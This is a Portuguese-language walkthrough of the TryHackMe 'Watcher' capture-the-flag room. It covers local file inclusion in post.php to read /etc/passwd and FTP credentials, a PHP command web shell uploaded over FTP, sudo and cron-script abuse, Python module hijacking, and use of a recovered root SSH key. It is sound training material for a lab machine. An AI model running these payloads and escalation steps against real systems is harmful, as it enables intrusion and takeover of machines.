# Watcher

Sala: [Watcher](https://tryhackme.com/room/watcher) · Categoria: Challenge

## Preparação

Inicie a Lab Machine e use a Kali local pela VPN. Identifique FTP, SSH e HTTP com `nmap -sC -sV -p- <IP>`. Nos comandos abaixo, substitua `<IP>` pelo endereço da instância. As sete flags aparecem em sequência; guarde a evidência de cada etapa antes de avançar.

## Pergunta 1 - Flag 1

Leia `http://<IP>/robots.txt`. O próprio arquivo exibe a primeira flag e aponta para outro arquivo cuja leitura direta por HTTP é negada.

```bash
curl -s "http://<IP>/robots.txt"
```

Resposta: `FLA...`

## Pergunta 2 - Flag 2

Abra um dos artigos e observe `post.php?post=...`. O parâmetro `post` seleciona um arquivo local. Confirme a inclusão com `/etc/passwd` e ajuste o número de `../` ao caminho do arquivo citado em `robots.txt`. Esse segundo arquivo revela usuário, senha de FTP e diretório de armazenamento. Entre no FTP, liste o conteúdo e leia `flag_2.txt`.

```bash
curl -sG --data-urlencode 'post=../../../../etc/passwd' "http://<IP>/post.php"
curl -sG --data-urlencode 'post=../../../../<ARQUIVO_DO_ROBOTS>' "http://<IP>/post.php"
ftp <IP>
```

Resposta: `FLA...`

## Pergunta 3 - Flag 3

No FTP autenticado, entre na pasta `files` gravável e envie um PHP de teste. A inclusão local de `post.php` executa esse arquivo no contexto `www-data`; use o parâmetro de comando para confirmar `id` e localizar a flag em diretórios web não indexados. Observe o caminho real da pasta FTP no arquivo da pergunta 2 e ajuste a travessia se necessário.

```bash
printf '%s\n' '<?php if (isset($_GET["cmd"])) { system($_GET["cmd"]); } ?>' > probe.php
# Na sessão FTP: cd files; put probe.php
curl -sG --data-urlencode 'post=../../../../home/ftpuser/ftp/files/probe.php' \
  --data-urlencode 'cmd=id' "http://<IP>/post.php"
curl -sG --data-urlencode 'post=../../../../home/ftpuser/ftp/files/probe.php' \
  --data-urlencode 'cmd=find /var/www/html -name flag_3.txt 2>/dev/null' "http://<IP>/post.php"
```

Leia o caminho encontrado com `cat` pelo mesmo mecanismo. Remova `probe.php` do FTP ao terminar.

Resposta: `FLA...`

## Pergunta 4 - Flag 4

Na sessão `www-data`, execute `sudo -l`. Confirme a regra sem senha para `toby`, abra uma shell como essa conta e leia `/home/toby/flag_4.txt`.

```bash
sudo -l
sudo -u toby /bin/bash
cat /home/toby/flag_4.txt
```

Resposta: `FLA...`

## Pergunta 5 - Flag 5

Como Toby, leia sua nota, `/etc/crontab` e `/home/toby/jobs/cow.sh`. Confirme que o cron executa o script como `mat` e que Toby pode editá-lo. Guarde uma cópia e acrescente uma ação temporária que copie a flag para um arquivo legível. Após a próxima execução do cron, leia o resultado e restaure o script original.

```bash
cp /home/toby/jobs/cow.sh /home/toby/jobs/cow.sh.bak
printf '\ncat /home/mat/flag_5.txt > /tmp/watcher-flag5\n' >> /home/toby/jobs/cow.sh
# Aguarde a execução indicada em /etc/crontab.
cat /tmp/watcher-flag5
cp /home/toby/jobs/cow.sh.bak /home/toby/jobs/cow.sh
```

Resposta: `FLA...`

## Pergunta 6 - Flag 6

Como Mat, consulte `sudo -l` e leia o script Python autorizado como `will`. Ele importa `cmd.py` do diretório gravável por Mat. Salve uma cópia do módulo, acrescente temporariamente uma leitura da flag de Will e execute **o comando exato permitido pelo sudoers**. Se o script exigir argumentos, passe os indicados nele. Restaure o módulo logo depois.

```bash
cp /home/mat/scripts/cmd.py /home/mat/scripts/cmd.py.bak
cat >> /home/mat/scripts/cmd.py <<'PY'
from pathlib import Path
Path('/tmp/watcher-flag6').write_text(Path('/home/will/flag_6.txt').read_text())
Path('/tmp/watcher-key.b64').write_text(Path('/opt/backups/key.b64').read_text())
PY
sudo -u will /usr/bin/python3 /home/mat/scripts/will_script.py
cat /tmp/watcher-flag6
cp /home/mat/scripts/cmd.py.bak /home/mat/scripts/cmd.py
```

O acesso de Will à pasta de backups também disponibiliza a pista necessária à última etapa.

Resposta: `FLA...`

## Pergunta 7 - Flag 7

A cópia temporária de `key.b64` contém uma chave SSH privada codificada em Base64. Decodifique-a, restrinja a permissão a `600` e use-a para entrar como root. Leia `/root/flag_7.txt`; depois remova arquivos temporários e encerre a Lab Machine.

```bash
base64 -d /tmp/watcher-key.b64 > /tmp/watcher-root.key
chmod 600 /tmp/watcher-root.key
ssh -i /tmp/watcher-root.key root@<IP>
cat /root/flag_7.txt
```

Resposta: `FLA...`

## Arquivos auxiliares

Este guia não requer arquivos auxiliares; os comandos estão no próprio texto.